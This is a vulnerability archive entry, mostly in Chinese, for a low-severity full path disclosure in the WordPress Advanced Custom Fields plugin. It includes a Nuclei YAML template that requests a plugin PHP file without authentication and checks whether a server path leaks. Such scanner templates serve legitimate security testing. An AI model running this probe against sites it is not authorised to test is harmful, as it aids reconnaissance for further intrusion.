---
title: 'wp-acf-fpd: Advanced Custom Fields (ACF) - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Advanced Custom Fields (ACF)
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-acf-fpd.yaml
biupoc_url: https://poc.biu.life/ti/U-Pj4qp33o4b5xVIc4_B2PoPisJClB75axP4j20-XmAM0UVLuct-gFVlCcjWiW6v3kyRRRM-Ud4kS0mbLSBaqdd9aAXZ2fajL55fOFTg-q0yw-XXGIX_
references:
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20057204026
- https://s4e.io/tools/advanced-custom-fields-acf-full-path-disclosure-scanner
- https://pentest-tools.com/vulnerabilities-exploits/advanced-custom-fields-acf-full-path-disclosure_28536
- https://github.com/projectdiscovery/nuclei-templates/tree/wp-acf-fpd
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-advanced-custom-fields-acf-information-disclosure-6-0-2
---

# wp-acf-fpd: Advanced Custom Fields (ACF) - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U-Pj4qp33o4b5xVIc4_B2PoPisJClB75axP4j20-XmAM0UVLuct-gFVlCcjWiW6v3kyRRRM-Ud4kS0mbLSBaqdd9aAXZ2fajL55fOFTg-q0yw-XXGIX_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Advanced Custom Fields (ACF)
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Advanced Custom Fields (ACF) for WordPress contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-acf-fpd

info:
  name: Advanced Custom Fields (ACF) - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    Advanced Custom Fields (ACF) for WordPress contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://www.advancedcustomfields.com
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/advanced-custom-fields/"
  tags: debug,wordpress,wp,wp-plugin,acf,fpd,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/advanced-custom-fields/includes/fields/class-acf-field-accordion.php'

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - '/[a-zA-Z0-9_\-/]+/wp-content/plugins/advanced-custom-fields/includes/fields/class-acf-field-accordion\.php'

      - type: word
        part: content_type
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008276768632023d166cc5ea1acd53aa069a50bc107007aa30589490df74613ddf02203b5e53cafb9439a9f83ffe0f076c1e3bed3690e6e25168f82537399071d1038f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-acf-fpd-advanced-custom-fields-acf-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-acf-fpd-advanced-custom-fields-acf-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-acf-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20057204026
- https://s4e.io/tools/advanced-custom-fields-acf-full-path-disclosure-scanner
- https://pentest-tools.com/vulnerabilities-exploits/advanced-custom-fields-acf-full-path-disclosure_28536
- https://github.com/projectdiscovery/nuclei-templates/tree/wp-acf-fpd
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-advanced-custom-fields-acf-information-disclosure-6-0-2
